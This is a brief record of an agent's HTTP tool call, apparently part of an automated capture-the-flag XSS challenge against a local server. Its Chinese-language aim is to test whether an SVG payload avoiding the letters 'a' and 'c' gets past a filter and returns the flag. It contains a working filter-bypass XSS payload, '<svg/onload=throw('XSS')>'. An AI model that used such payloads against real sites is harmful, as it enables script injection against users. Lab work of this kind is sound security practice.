# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证完全不含a/c字符的SVG payload是否绕过过滤并触发XSS或返回flag","directly_call_identifier":"xss_svg_onload_throw_no_ac","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"Sorry","method":"POST","post-params":"name=\u003csvg/onload=throw('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"identifier":"xss_svg_onload_throw_no_ac","next_movements":[{"id":"xss_no_a_payload_bypass","op":"doing"}]}
```

